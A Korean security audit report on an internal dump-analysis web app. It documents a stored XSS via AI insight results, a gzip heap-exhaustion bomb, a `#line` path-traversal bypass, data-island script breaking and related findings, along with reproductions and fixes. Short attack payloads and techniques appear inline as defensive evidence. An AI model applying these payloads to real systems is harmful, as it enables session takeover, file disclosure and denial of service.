# S3. 입력 검증·웹 인젝션·파일 처리 — 조사 결과

> 기간: 2026-12-15 · 대상 커밋: `7364c8d` (v2.7.15, 운영 18080 배포본과 같다) · 기준: 행안부 1-1 · 1-2 · 1-3 · 1-4 · 1-6 · 1-7 · 1-8 · 1-9 · 1-10 · 1-12 · 1-13 · 1-14 · 1-15 · 1-17 · 7-1, KISA 웹 'XSS·파일 업로드·경로 추적'
> 상태: **완료** — 조사 단계라 코드는 고치지 않았다. 조치는 사용자 결정을 받아 별도로 한다. **12-15 S3-001 조치됨**(3절 S3-001 상태, S3-005 일부). **12-18 S3-003·004·005·006·008·010·014 조치**(7절, 14:38 운영 반영 — 2.7.15 유지). **12-18 3차 S3-007·009·013 조치**(8절, v2.7.16). **12-19 S3-002 조치 · S3-015 수용**(9절).

## 1. 수행한 범위와 방법

| 계획 항목 | 한 것 | 하지 못한 것과 이유 |
|---|---|---|
| 1 경로 조작·자원 삽입 | S1 표의 '파일명 입력' 행과 검증 미호출 5행을 다시 추적했다. 도메인별 경로 조립, `?file=`, `getName()` 경계, 심볼릭 링크도 보았다. 코어 소스 보기(S1-007 잔여)는 실제 gcc·gdb·앱 파서로 재현했다(S3-004) | — |
| 2 압축 해제 | sysroot 번들(tar·zip 11가지 경우), RAG ZIP, 힙·GC·스레드 `.gz`, MAT 결과 ZIP 을 실제 클래스로 시험했다 | 운영 크기(512MB 힙)에서의 정확한 임계값은 재지 않았다(가용성 시험 금지, S0 3절 4) |
| 3 파일 업로드 | 업로드 엔드포인트 7종의 확장자·내용·저장 위치·덮어쓰기·실패 정리·이름 문자를 표로 정리했다(4.2). 업로드 파일명 제어문자는 Tomcat 11.0.30 multipart 파서를 메모리에서 돌려 확인했다 | — |
| 4 XSS | DOM HTML 싱크 후보 **401곳**을 전부 판정했다(`data/xss-sinks.csv`). `th:utext` 5곳, 인라인 JS(H22), MAT HTML 정제·iframe, 덤프 유래 문자열, 정규식에 안 잡히는 싱크(`eval`·`location`·`window.open` 등)도 보았다. **조작한 힙 덤프**(클래스명·스레드명·시스템 속성에 페이로드)를 만들어 실제 MAT 와 앱 파서에 넣었다 | LLM 출력 렌더링은 이스케이프 여부만 보았다. 프롬프트 주입 자체는 S8 |
| 5 SQL | `JdbcTemplate`·`@Query` 25개·`Specification`·정렬 파라미터를 전수 확인했다 | — |
| 6 SSRF | 외부 HTTP 4개 클래스의 목적지 출처, 연결 시험 API 5종의 권한·요청 값 처리·자격 증명 폴백을 추적했다 | — |
| 7 리다이렉트·응답 분할 | `redirect:`·`sendRedirect`·`Location`·`Content-Disposition`·클라이언트 쪽 이동을 전수 확인했다 | — |
| 8 정규식·형식 문자열·정수 | 비상수 정규식·`String.format`·로거 포맷·범위 파라미터를 확인했다 | 정규식 실행 시간 상한(누수 규칙)은 S7 |
| 9 XML·LDAP·코드 삽입 | 관련 API 사용처를 검색하고 openhtmltopdf(PDF) 입력 경로를 확인했다 | — |
| 10 보안 결정 입력 | 요청 값으로 역할·소유자를 정하는 곳, IP 헤더, 호스트·DNS 판정을 확인했다 | — |

**운영 접촉: 없음.** 운영 앱(18080)에 요청을 보내지 않았고 운영 DB 도 조회하지 않았다. 원격 서버에도 접속하지 않았다. 시험은 모두 이 서버의 스크래치 디렉터리에서 했다.
- **MAT CLI 1회** — 2026-12-15 10:32 KST. 조작한 25MB 덤프를 앱과 같은 인자로 돌렸다(`-vmargs -Xmx384m`, `nice`, 약 10초).
- **gcc·gcore·gdb** — 시험용 프로그램의 코어를 만들어 읽었다.
- **헤드리스 Chrome(`file://`)** — 화면 재현에 썼다.
- **앱 클래스 직접 호출** — 컴파일된 앱 클래스(`target/classes`)를 스크래치 Java 에서 불렀다. 로그는 콘솔로만 냈다.

이 단계에서 만든 검증용 자원(`sectest-` 이름)은 스크래치에만 있고 운영에는 없다. 시험 프로그램은 이 세션 scratchpad `s3/` 에 두었고 저장소에 넣지 않았다.

검토는 네 갈래로 나눠 했다. XSS 싱크 분류 2건과 파일 처리 1건은 에이전트에게 나눠 맡겼다. 에이전트가 올린 '발견' 후보는 모두 직접 코드와 재현으로 다시 확인한 것만 적었다. 마지막으로 결론을 알려 주지 않은 독립 에이전트가 공격자 관점으로 한 번 더 보았다(6절).

## 2. 요약

| 등급 | 건수 | 발견 |
|---|---:|---|
| 상 | 0 | — |
| **중** | **2** | **S3-001** 일반 USER 가 비교 화면의 AI 결과에 스크립트를 심는다 — 그 화면을 여는 사람(관리자 포함)의 브라우저에서 클릭 없이 실행된다 · **S3-002** 개행 없는 GC 로그 `.gz` 한 개(약 100KB)로 앱 힙이 고갈된다 |
| 하 | 13 | S3-003 결과 JSON 데이터 섬이 `<` 를 이스케이프하지 않아 `<!--<script>` 한 줄로 화면이 멈춘다 · S3-004 코어 소스 보기의 '프레임 위치' 검사를 `#line` 지시어로 우회한다(S1-007 잔여) · S3-005 AI 인사이트 API 가 키를 검사하지 않아 다른 분석의 AI 결과를 덮어쓰고 지운다 · S3-006 JS 문자열 문맥에 HTML 이스케이프만 적용(4곳) · S3-007 이스케이프 누락 — 관리자·본인·외부 응답 출처(4곳) · S3-008 힙 덤프 삭제가 이름 접두로 다른 파일까지 지운다 · S3-009 코어 실행 파일 덮어쓰기·sysroot 번들 이름 선점·staging 경로 충돌 · S3-010 업로드 파일명 제어문자로 감사 로그를 위조한다 · S3-011 힙 덤프 `.gz` 해제에 출력 상한이 없다 · S3-012 RAG 연결 시험이 저장된 자격 증명을 요청한 URL 로 보낸다(ADMIN) · S3-013 MAT HTML 심층 방어 — 정제기가 `javascript:` 를 허용하고 MAT 원문을 같은 출처로 낸다(S1-012 확정) · S3-014 전송 이력 CSV 가 수식을 중화하지 않는다 — USER 가 정한 서버 이름이 엑셀 수식이 된다 · S3-015 USER 가 등록한 host:port 로 SSH 연결 시험을 해 내부 포트 상태를 알아낸다 |
| 정보 | 4 | S3-016 누수 규칙 권장 조치는 HTML 로 렌더되고 템플릿 치환값을 이스케이프하지 않는다(지금은 덤프 값이 안 들어감) · S3-017 업로드 실패 잔존물·오류 응답의 서버 절대경로 · S3-018 검색어의 LIKE 와일드카드 미이스케이프 · S3-019 MAT 로그 조회 범위 계산 오버플로(500 응답) |
| 양호·해당 없음 | 4절 | SQL 바인딩, 리다이렉트, 응답 분할, 인라인 JS(3.1.7), MAT 이스케이프(실측), 압축 해제 가드, 업로드 디렉터리 비서빙, XML·코드·LDAP 미사용, PDF 입력 이스케이프, 보안 결정 입력 등 |

**가설 판정**
- **H10 확인** — `th:utext` 는 실제로 5곳이다(계획서의 6곳은 `gc-log/analyze.html:392` 주석 한 줄을 센 것). 스크립트가 실행되는 곳은 없다. 데이터 섬 2곳은 S3-003(화면 정지), 누수 권장 조치 1곳은 S3-016 정보, MAT HTML 2곳은 S3-013 심층 방어로 정리했다. DOM 싱크 401곳 중 발견은 S3-001·006·007 의 9곳이다.
- **H22 반증(현 버전)** — Thymeleaf 3.1.7 의 `[[…]]` 는 `<` 를 `<`, `</` 를 `<\/` 로 바꾼다(실측). 비교로 돌린 3.1.5 는 `<` 를 그대로 내서 `<!--<script>` 가 통과한다. **사내망 운영본 2.7.10(Boot 4.1.1 = Thymeleaf 3.1.5)은 이 상태다** → 2.7.11 이상 반입 때 해소된다(S9-0-004).
- **S9-0-009(OWASP sanitizer 정책) 판정** — style 은 CSS 스키마로 걸러진다(`position`·`url(javascript:)` 제거, 실측). SVG·`xlink:href`·`on*` 은 제거된다. 남는 문제는 `javascript:` 링크 허용 하나다(S3-013).
- **S1 넘김 항목**
  - S1-012 확정 → S3-013.
  - 파일명 검증 미호출 5행:
    - E040 은 DB 조건만이라 양호다.
    - E120·E123 은 S3-005.
    - E285 는 S4 에서 다뤘다.
    - E320 은 서비스 계층에서 검증해 양호다.
  - SQL 상수 연결 2곳은 양호다.
  - sysroot 해제 가드는 양호다.

**가장 먼저 볼 것:** S3-001 은 일반 USER 한 명이 관리자 세션을 가로챌 수 있는 길이다(관리자가 그 비교 화면을 열면 관리자 API 를 스크립트가 대신 부른다). S3-002 는 USER 한 명이 업로드 한 번으로 모든 사용자의 서비스를 멈춘다. 두 건 모두 수정 범위가 작다(5절 조치 방향).

## 3. 발견 사항

### S3-001 [중] 일반 USER 가 비교 화면의 AI 결과에 스크립트를 심는다 — 여는 사람의 브라우저에서 클릭 없이 실행된다
- 기준: 행안부 1-4 · OWASP A03 · KISA 웹 'XSS(저장형)'
- 위치
  - 저장 입구: `controller/HeapAiApiController.java:310` `POST /api/llm/insight/save` — USER 허용이고 `SecurityConfig` 에 ADMIN 규칙이 없다. 본문의 `filename` 을 키로 쓰는데 형식·소유자를 검사하지 않는다. `insightData` 맵은 민감정보 가림(`maskInPlace`)만 거쳐 그대로 저장된다(`service/AiInsightManager.java` `persistInsight` — JSON 전체 저장).
  - 같은 결과를 내는 두 번째 입구: `POST /api/llm/compare/analyze`(`:399`) — 프롬프트를 클라이언트가 보내고, LLM 응답 JSON 을 `toStore.putAll(dataMap)`(`:463`)로 그대로 저장한다. severity 정규화도 없다.
  - 싱크: `templates/compare.html:1931` `cmpAiShowResult`.
    - `latencyMs` 를 이스케이프 없이 붙인다(`:1965`).
    - 위험도 라벨은 4개 값이 아니면 `severity.toUpperCase()` 원문이다(`:1942`).
    - 그 결과를 `innerHTML` 로 넣는다(`:1987`).
  - 자동 실행: 페이지를 열면 `initCmpAi`(`:2037`) → `cmpAiLoadSaved`(`:1772`)가 `GET /api/llm/compare/insight` 로 저장본을 불러 `cmpAiShowResult` 를 부른다. LLM 이 꺼져 있어도 불러온다.
- 내용: 비교 결과의 키는 `"__compare__:" + sha256(base + "|" + target)` 앞 40자다(`:526`). 공격자가 두 파일 이름으로 계산할 수 있다. 공격자는 이 키에 `{"summary":"…","latencyMs":"<img src=x onerror=…>"}` 를 저장한다. 다른 사용자가 `/compare?base=A&target=B` 를 열면 스크립트가 그 사람의 세션으로 실행된다. 비교 이력 화면에서 들어가거나 공격자가 보낸 사내 링크를 누르는 것으로 충분하다.
- 근거
  - 서버: 코드 추적. 저장 API 에 키·내용 검사가 없고, 조회 API(`:484`~)는 가림만 거친 저장 맵에 `found` 등을 더해 그대로 돌려준다.
  - 화면: **재현**. 실제 `compare.html` 스크립트 블록(1452~2072행)을 그대로 떼어 헤드리스 Chrome 에서 실행했다. 서버 응답만 스텁으로 넣었다. 페이지를 여는 것만으로 `onerror` 가 실행됐다(`data-xss="latency"` 확인).
- 전제 조건·영향
  - 공격자는 로그인한 USER 면 된다. 피해자는 그 비교 화면을 열어야 한다(사용자 상호작용).
  - 피해자가 ADMIN 이면 스크립트는 페이지의 CSRF 토큰(`<meta name="_csrf">`)을 읽어 관리자 API 를 부를 수 있다. 계정 생성·역할 변경, LLM·RAG 접속 주소 변경이 가능하다.
  - 그래서 결과는 '관리자 계정 탈취' 수준이다. 사용자 상호작용이 필요하므로 '중'으로 둔다(마스터 2절 위험도 기준).
- 점검 도구 지적 가능성: 높음(`innerHTML` + 미이스케이프 연결)
- 조치 방향(안)
  1. `compare.html:1965` 의 `latencyMs` 를 숫자로 바꿔 넣고(`Number(...)`), `sm.label` 도 `escHtml` 로 감싼다.
  2. `/api/llm/insight/save` 는 키를 서버가 정한다. 힙 파일명이면 `FilenameValidator`, 비교면 base·target 을 받아 서버가 키를 계산한다. 저장 필드는 허용 목록으로 제한하고, 숫자 필드는 숫자만 받는다.
  3. 비교 분석 응답도 GC·스레드 덤프처럼 severity 를 4개 값으로 정규화하고 `latencyMs` 는 서버 값으로 덮어쓴다.
- 관련 가설: H10
- 상태: **조치됨(2026-12-15, 사용자 지시 "S3-001 개선 진행하세요." — 16:31 운영 반영, 2.7.15 유지)** — 함정 110
  - 화면: `compare.html` `cmpAiShowResult` 가 위험도 라벨을 `escHtml` 로 감싸고, `latencyMs` 는 `Number()` 로 바꿔 양수일 때만 정수로 쓴다. `severity` 가 문자열이 아니어도 깨지지 않게 `String()` 으로 읽는다.
  - 저장 키: 힙 API(`/api/llm/analyze`·`/api/llm/insight/save`)가 `heapInsightKey` 로 `FilenameValidator.validate` 뒤 **밑줄로 시작하고 콜론이 든 이름**을 거부한다. 확장자 제한을 끈 상태에서도 막히고, 대소문자·전각·결합 문자·폭 없는 문자 변형을 접어서 본다(DB 비교 규칙에 기대지 않음). 분석 요청은 LLM 을 부르기 전에 400 이다.
  - 저장 내용: 수동 저장은 숫자가 아닌 `latencyMs` 를 버린다. 힙·비교 분석은 LLM 응답 JSON 을 먼저 합치고 `model`·`latencyMs`·`compareBase/Target` 를 뒤에 넣어 응답이 서버 값을 덮지 못한다. 비교 위험도는 `critical|high|medium|low` 로 맞추고 모르는 값은 지운다(원문은 `severityRaw`, 화면은 UNKNOWN).
  - 검증: `AiInsightKeyGuardTest` 11건, 전체 1629건 통과. 조사 때 쓴 헤드리스 Chrome 재현(실제 스크립트 블록 + 응답 스텁)을 수정본으로 다시 돌려 `latencyMs`·`severity` 페이로드 모두 실행되지 않음(라벨은 글자 그대로, latency 줄은 생략)을, 수정 전 블록은 그대로 실행됨(대조군)을 확인했다.
  - 남은 것: 이미 저장된 비교 인사이트에 공격 값이 있어도 화면은 이제 이스케이프한다. 운영 DB 의 기존 `__compare__:` 행은 조회하지 않았다(읽기 전용 확인은 운영 반영 때 선택).

### S3-002 [중·**조치됨** 2026-12-19] 개행 없는 GC 로그 `.gz` 한 개로 앱 힙이 고갈된다
- 기준: 행안부 1-6(업로드 검증) · CWE-400 · KISA 웹 '파일 업로드'
- 위치
  - 업로드 즉시: `service/GcLogAnalyzerService.java:1346~1360` `sniffFormat`.
    - `BufferedReader.readLine()` 이 한 줄을 끝까지 모은 **뒤에** 64KB 를 센다.
    - 입구는 `POST /api/gc-log/upload`(USER) → `controller/GcLogApiController.java:104~105`.
  - 같은 패턴이 있는 곳:
    - `GcLogAnalyzerService.java:401` `headLines`
    - `:574` 부근 `lastTimestampStreaming`
    - `parser/gclog/GcLogEngine.java:137·233`(형식 판별)
    - `:153`(분석 본체). 본체의 2GB 상한(`:125`)은 바이트 상한이고, 줄 자르기(`:160`)는 `readLine()` 이 끝난 뒤에 한다.
- 내용: 개행이 없는 큰 내용을 gzip 으로 올리면 해제된 내용 전체가 문자열 하나로 쌓인다. 압축률이 높아 작은 파일로 수백 MB 를 만든다.
- 근거: **재현**(실제 클래스, 스크래치).
  - 개행 없는 100MB(gz 101,942바이트)를 `-Xmx64m` 에서 `sniffFormat` 에 넣었다. 1.3초 만에 `OutOfMemoryError: Java heap space` 가 났다.
  - 16MB 는 정상 종료했다. 그러니 기준은 앱의 상한이 아니라 힙 크기다.
  - 비교로, 스레드 덤프 판별(`ThreadDumpFormatDetector`, 줄을 읽는 도중에 자르는 리더)은 같은 입력을 673ms 에 정상 처리했다.
- 전제 조건·영향
  - USER 면 된다. 운영 힙은 `-Xmx512m`(`env.sh`)이다. 교차 검토가 같은 최대 힙(512MB)의 별도 JVM 에서 **583,194바이트 gz(개행 없는 6억 바이트)로 1.7초 만에 OOM** 을 냈다(실제 `sniffFormat`, 스크래치 `xreview/gzbomb/`). 운영 앱은 이미 힙을 쓰고 있으므로 임계는 이보다 작다. 운영 앱에는 시험하지 않았다(S0 3절 4).
  - 할당이 몰리는 동안 다른 요청 스레드도 할당에 실패해 앱 전체가 불안정해진다. 반복하면 지속적인 서비스 거부가 된다.
  - `OutOfMemoryError` 는 `catch (IOException)`(`GcLogApiController:123`)에 걸리지 않는다. 그래서 파일이 DB 등록 없이 남고, 같은 이름으로 다시 올리면 409 로 막힌다.
- 점검 도구 지적 가능성: 낮음(정적 도구는 `readLine` 길이를 잘 보지 않는다)
- 조치 방향(안): 스레드 덤프의 `LineReader` 처럼 줄을 읽는 도중에 자르는 리더로 다섯 곳을 바꾼다. 업로드 실패 정리는 `finally` 로 옮긴다. S7(자원 고갈)과 함께 회귀 테스트를 둔다.
- 상태: **조치됨(2026-12-19, 사용자 지시)** — 줄을 읽는 도중에 자르는 `BoundedLineReader` 로 여섯 곳을 바꾸고 업로드 정리를 `finally` 로 옮겼다. 9절

### S3-003 [하·**조치됨** 2026-12-18] 결과 JSON 데이터 섬이 `<` 를 이스케이프하지 않아 `<!--<script>` 한 줄로 화면이 멈춘다
- 기준: 행안부 1-4 · HTML 표준 'script data double escaped state'
- 위치
  - 대시보드: `templates/index.html:948` `<script type="application/json" id="dashDetectData" th:utext="${dailyDetectJson}">`.
    - 이 값은 `controller/HeapDumpViewController.java:254·260` `toDataIsland` 가 만든다. `</` 만 `<\/` 로 바꾼다(`:265`).
  - GC 로그 결과: `templates/gc-log/analyze.html:393`.
    - `controller/GcLogViewController.java:98` 이 역시 `</` 만 바꾼다.
- 내용: `<script>` 안에서 `<!--` 다음에 `<script>` 가 나오면 브라우저는 '이중 이스케이프' 상태에 들어간다. 그러면 템플릿의 `</script>` 가 요소를 닫지 못한다. 그 뒤 마크업과 스크립트는 다음 `-->` 와 `</script>` 가 나올 때까지 JSON 요소 안의 글자가 된다.
  - **대시보드**: 사용자 문자열은 서버 시리즈 이름이다. USER 가 `POST /api/history/{filename}/hostname`(`HeapHistoryApiController.java:187`, 길이만 100자로 자름 `HeapDumpAnalyzerService.java:3636`)으로 누수 의심이 있는 힙 분석의 호스트명을 `<!--<script>` 로 바꾸면 된다. 956행의 `-->` 뒤 첫 `</script>`(1100행)까지가 삼켜져 **모든 사용자의 대시보드에서 탐지 현황 구역과 그 안의 스크립트가 사라진다.**
  - **GC 결과 화면**: 결과 JSON 의 `rawSample.head` 는 로그 앞 40줄 원문이다(`GcLogEngine.java:212`, `GcLogResultCodec.java:89`). 첫 줄이 `<!--<script>` 인 로그를 올리면 섬 뒤에 `-->` 가 없어 `gc-log-analyze.js` 까지 삼켜진다. **그 결과 화면이 통째로 비어 보인다.**
- 근거: **재현**.
  - 실제 Jackson 직렬화와 같은 치환으로 만든 페이지를 헤드리스 Chrome 에서 열었다. 섬 뒤 요소와 스크립트가 JSON 요소의 글자가 됐고, 뒤 스크립트가 실행되지 않았다.
  - GC 로그 첫 줄이 결과 JSON 에 원문으로 들어가는 것은 실제 `GcLogEngine`·`GcLogResultCodec` 로 확인했다.
- 전제 조건·영향: USER 면 된다. 코드 실행은 되지 않는다. 삼켜지는 것은 템플릿 마크업이고 공격자 문자열은 JSON 안에 머문다. 공용 화면의 무결성·가용성 문제다. 호스트명을 되돌리거나 GC 로그를 지우면 복구된다.
- 점검 도구 지적 가능성: 중간(`th:utext` 는 도구가 반드시 짚는다 — 소명하려면 이 조치가 필요하다)
- 조치 방향(안): 데이터 섬 직렬화에서 `<`·`>`·`&` 를 `<`·`>`·`&` 으로 바꾼다. Jackson `CharacterEscapes` 를 쓰거나 공용 헬퍼 하나로 두 곳을 묶는다. JSON 의미는 같다.
- 상태: **조치됨(2026-12-18)** — 공용 `JsonDataIsland.escape` 가 `<`·`>`·`&` 를 JSON 유니코드 이스케이프로 바꾼다. 대시보드·GC 결과 두 섬이 함께 쓴다. 7절

### S3-004 [하·**조치됨** 2026-12-18] 코어 소스 보기의 '프레임 위치' 검사를 `#line` 지시어로 우회한다 (S1-007 잔여)
- 기준: 행안부 1-3 · CWE-22
- 위치: `service/CoreDumpAnalyzerService.java:1553` `readSourceContext`.
  - ① 위치가 그 코어 분석 결과의 프레임 위치인지 본다.
  - ② 절대경로인지 본다.
  - ③ 요청 경로와 실제 경로의 확장자를 본다(`SOURCE_EXTENSIONS` `:1546`).
  - ④ 금지 디렉토리(`/proc /sys /dev /etc /root /boot /run /var/lib /var/log` + 앱 디렉토리)를 거른다.
  - ⑤ 일반 파일인지, 4MB 이하인지 본다.
  - 프레임 위치는 gdb 출력에서 온다(`parseFrameLine` `:1073`).
- 내용: ① 의 '분석 결과'는 업로더가 올린 코어·실행 파일에서 나온다. 컴파일러의 `#line N "/아무/경로.c"` 지시어(또는 `-fdebug-prefix-map`) 한 줄로 프레임 위치를 원하는 절대경로·줄 번호로 정할 수 있다. 그러면 금지 디렉토리 밖에 있는, 허용 확장자 파일의 원하는 줄 ±30줄을 읽는다. 허용 확장자는 `.c .h .cpp .go .rs .s .inc .def …` 이다. 함수를 여러 개 두면 프레임도 여러 개라 파일 전체를 나눠 읽을 수 있다.
- 근거: **재현**(스크래치).
  - `#line 2 "<스크래치>/victim/notes.c"` 를 넣은 프로그램을 gcc 로 만들고 `gcore` 로 코어를 떴다.
  - gdb 가 프레임 위치를 그 경로로 냈다.
  - 그 줄을 **실제 앱의 `parseFrameLine`** 이 그대로 위치로 읽었다.
  - 검사 ②~⑤(`hasSourceExtension`·`isUnderDeniedRoot`, 앱과 같은 작업 디렉토리)를 모두 통과했다.
  - 운영 앱에 업로드하는 마지막 단계는 하지 않았다(S0 3절).
- 전제 조건·영향
  - USER 면 된다.
  - 읽히는 것은 소스 확장자 파일뿐이다. 예: 다른 사용자의 `/home`·`/opt`·`/tmp` 아래 C·Go 소스, `.inc` 설정 조각.
  - 앱이 root 로 도는 이 서버에서는 권한 제한도 없다. 사내망은 별도 계정이다.
  - S1-007 의 '아무 파일' 에서 '소스 확장자 파일' 로 줄어든 잔여 위험이다.
- 점검 도구 지적 가능성: 낮음
- 조치 방향(안)
  - (가) 소스 보기를 **허용 루트 아래**로 제한한다. 루트는 sysroot 번들·관리자가 지정한 소스 디렉토리 등이다. S1-007 때 '분석 폴더로 제한' 안을 버린 이유는 gdb 소스가 원래 경로에 있어서였다. 그래서 루트를 설정값으로 두는 방식이 맞다.
  - (나) 금지 목록에 `/home`·`/opt`·`/tmp`·`/var` 전체를 더한다.
  - (다) 기능을 ADMIN 전용으로 둔다.
- 관련: S1-007(조치됨), S4 교차 검토 항목(추정 → 이번에 확인)
- 상태: **조치됨(2026-12-18)** — 조치 방향 (가). `coredump.source.allowed-roots`(기본 `/usr/src,/usr/include,/usr/local/src,/usr/local/include`) 아래의 실제 경로만 연다. 7절

### S3-005 [하·**조치됨** 2026-12-18] AI 인사이트 API 가 키를 검사하지 않아 다른 분석의 AI 결과를 덮어쓰고 지운다
- 기준: 행안부 1-3(자원 삽입) · 2-2(인가)
- 위치: `controller/HeapAiApiController.java`.
  - `POST /api/llm/analyze`(`:201`, 본문 `filename` → 저장 `:~280`)
  - `POST /api/llm/insight/save`(`:310`)
  - `GET`·`DELETE /api/llm/insight/{filename}`(`:358`·`:376`)
  - 모두 `FilenameValidator` 를 부르지 않는다. GC·코어·스레드 덤프의 같은 API 는 검사한다.
- 내용: AI 인사이트 테이블은 도메인을 키 접두로 나눈다. 접두는 `__gclog__:`·`__threaddump__:`·`__core__:`·`__heapthreads__:`·`__compare__:` 이다. 힙 API 에 이 키를 그대로 넣으면 다른 도메인의 AI 결과를 덮어쓰거나 지울 수 있다.
  - 힙 분석 API 는 프롬프트를 클라이언트에게서 받는다. 그래서 공격자가 원하는 내용을 'GC 로그 X 의 AI 분석' 으로 저장해 다른 사용자에게 보여 줄 수 있다.
  - 경로 쪽은 `resultDirectory()` 의 `getName()` 이 막는다. 본문 `filename` 에 `..` 를 넣어도 닿는 파일은 `/opt/heapdumps/ai_insight.json` 이라는 이름 하나뿐이다.
- 근거: 코드 추적. 키 접두는 각 서비스의 `insightKey` 상수다.
- 전제 조건·영향: USER 면 된다. AI 결과의 무결성 문제다. XSS 는 S3-001(비교 화면)에서만 성립한다. 힙·GC·스레드·코어 화면은 이스케이프한다.
- 조치 방향(안): 힙 API 의 키를 `FilenameValidator.validate` 로 검사하고 `__` 로 시작하는 키를 거부한다. 수동 저장(`insight/save`)은 S3-001 조치 2 와 함께 정리한다.
- 상태: **조치됨** — 쓰기 경로(`/api/llm/analyze`·`/api/llm/insight/save`)는 12-15(S3-001 과 함께), 조회·삭제(`GET`·`DELETE /api/llm/insight/{filename}`)는 12-18 에 같은 `heapInsightKey` 검사를 넣었다(합성 키 400). 7절

### S3-006 [하·**조치됨** 2026-12-18] JS 문자열 문맥에 HTML 이스케이프만 적용 (4곳)
- 기준: 행안부 1-4
- 위치와 출처

| 위치 | 값 | 출처 | 실행 조건 |
|---|---|---|---|
| `static/js/analyze.js:2218`(`renderHistogramFallback`, `:1942` 에서 넣음) | 클래스명 | **업로드한 힙 덤프**(다른 사용자에게 닿는다) | 상세 페이지가 없는 클래스 + Top Consumers 와 일치 + '상세 분석 보기' 클릭 |
| `templates/leak-rules.html:760·837` | 누수 규칙 이름 | ADMIN 입력·규칙 가져오기 파일 | 다른 관리자가 그 행의 삭제 클릭 |
| `static/js/gc-log-index.js:130` | 업로드 칩 파일명 | 본인이 고른 로컬 파일명(셀프) | 2개 이상 선택 후 × 클릭 |

- 내용: 모두 `onclick="f('…' + escHtml(x) + '…')"` 형태다. `escHtml` 은 `'` 를 `&#39;` 로 바꾼다. 그런데 브라우저가 속성값을 읽을 때 `&#39;` 를 다시 `'` 로 되돌린다. 그래서 JS 문자열을 벗어난다. 일부는 뒤에 `.replace(/'/g, "\\'")` 를 붙였지만, 이미 `'` 가 없어진 뒤라 아무 일도 하지 않는다.
  - 클래스명에는 `'`·괄호를 넣을 수 있다. 조작 덤프에서 JVM 이 `'`·공백·`<` 가 든 클래스명을 받아들이는 것을 확인했다.
  - 정상 데이터(`O'Reilly` 같은 규칙 이름)에서도 버튼이 깨진다.
  - 같은 패턴이 `analyze.js:2202·2705` 에도 있지만 지금은 값이 고정이라 닿지 않는다(교차 검토). 조치 때 함께 바꾼다.
- 근거: 코드 확인. `Common.escHtml`(`common.js:45`)은 `& < > " '` 를 바꾼다.
- 조치 방향(안): 인라인 `onclick` 에 값을 넣지 말고 `data-*` 속성(escHtml) + `addEventListener`·`this.dataset` 으로 바꾼다. 비슷한 지점이 다시 생기지 않도록 FRONTEND.md 에 규약을 둔다.
- 상태: **조치됨(2026-12-18)** — 6곳(`analyze.js` 3 · `leak-rules.html` 2 · `gc-log-index.js` 1)을 `data-*` + `this.dataset` 으로 바꿨다. 재발 방지 검사 `InlineHandlerStringGuardTest`, 규약 FRONTEND.md 함정 112. 7절

### S3-007 [하·**조치됨** 2026-12-18] 이스케이프 누락 — 관리자·본인·외부 응답 출처 (4곳)
| 위치 | 값 | 출처 | 비고 |
|---|---|---|---|
| `templates/llm-settings.html:820·824`(`:828` 함께) | 연결 시험 응답의 `model`·`error` | 외부 LLM 엔드포인트 응답(`LlmConfigService` 가 오류 본문을 그대로 붙임) | ADMIN 화면. 엔드포인트나 중간 경로를 장악해야 한다(`llm.ssl.verify=false` 면 중간자) |
| `templates/history.html:1237` | 탐지 심각도(class 속성) | 누수 규칙 `severityHint`(ADMIN, 16자) | 속성 주입 정도 |
| `static/js/upload-queue.js:494` | 업로드 오류 문구 | 서버가 되돌린 **본인** 파일명 | 셀프. 공격자가 HTML 이름의 파일을 먼저 올려 두면 같은 이름을 올리는 사람의 409 문구에서 실행되지만(교차 검토), 피해자가 그 이름의 파일을 직접 골라야 한다 |

- 조치 방향(안): `Common.escHtml` 로 감싼다. 심각도는 허용 값만 class 로 쓴다.
- 상태: **조치됨(2026-12-18)** — 네 곳 모두 이스케이프, 지연 시간은 `Number()`, 심각도는 허용 목록. 8절

### S3-008 [하·**조치됨** 2026-12-18] 힙 덤프 삭제가 이름 접두로 다른 파일까지 지운다
- 기준: 행안부 1-3(자원 지정) · 데이터 무결성
- 위치: `service/FileManagementService.java:407~423`.
  - 'MAT 인덱스 정리'로 `startsWith(stripExtension(safe) + ".")` 에 맞는 **모든 일반 파일**을 지운다.
  - `HeapDumpAnalyzerService.java:2703~2716` `deleteHistory` 도 같다.
  - 입구: `POST /delete/{f}`, `/api/files/bulk-delete`, `POST /history/delete/{f}?deleteHeapDump=true`.
- 근거: **재현**(실제 클래스, 스크래치). `deleteFile("app.hprof")` 를 부르자 `app.prod.hprof`·`app.20261215.hprof.gz`·`app.exec` 가 함께 지워지고 `apple.hprof` 만 남았다.
- 영향: 정상 사용에서도 생기는 데이터 유실이다. 예를 들어 `jeus.hprof` 를 지우면 `jeus.20261201.hprof` 도 사라진다. USER 는 원래 덤프를 지울 수 있으므로 권한 상승은 아니다. 다만 '확장자 검사' 로 보호되던 비덤프 파일까지 지울 수 있다.
- 조치 방향(안): 지울 대상을 MAT 산출물 이름(`{base}.*.index`·`{base}.threads`)으로 좁힌다.
- 상태: **조치됨(2026-12-18)** — 두 삭제 경로 모두 `FileManagementService.isMatArtifactOf`(MAT 산출물 이름만)로 좁혔다. 7절

### S3-009 [하·**조치됨** 2026-12-18] 코어 실행 파일 덮어쓰기 · sysroot 번들 이름 선점 · staging 경로 충돌
- 기준: 행안부 1-6
- 위치와 내용
  - **덮어쓰기**: 실행 파일 업로드(`controller/CoreDumpApiController.java:93~98`)와 첨부(`:379~384`)는 원본 이름 그대로 `transferTo` 한다. 존재 검사도 로그도 없다.
    - 이름을 업로더가 정하므로 **남의 코어 파일을 덮어쓸 수 있다.**
    - 덮어쓴 뒤에도 옛 DB 행과 분석 결과가 붙어 보인다.
    - 남의 코어 이름으로 페어링하면 그 코어가 목록에서 '연결된 실행 파일' 로 숨겨진다(`CoreDumpAnalyzerService.java:368`). 이쪽 코어를 지울 때 함께 지워진다(`:414`).
    - 코어 본 업로드 덮어쓰기(`:83~87`)는 이미 알려진 항목이다.
  - **번들 이름 선점**: `POST /api/core-dump/{f}/libs`(`:506~535`)는 그 코어가 있는지 보지 않는다.
    - 아무 이름에나 `sysroots/{f}/` 를 쌓는다(요청당 1GB, 누적 상한 없음).
    - 나중에 그 이름으로 올라오는 다른 사용자 코어의 `set sysroot` 에 그 번들이 쓰인다. 그러면 크래시 리포트의 함수명이 조작된다.
  - **staging 충돌**: 임시 해제 경로 `sysroots/{f}.staging`(`CoreDumpSysrootService.java:253~254·307`, `:199~204`)이 이름이 `{f}.staging` 인 다른 코어의 번들 디렉토리와 같다.
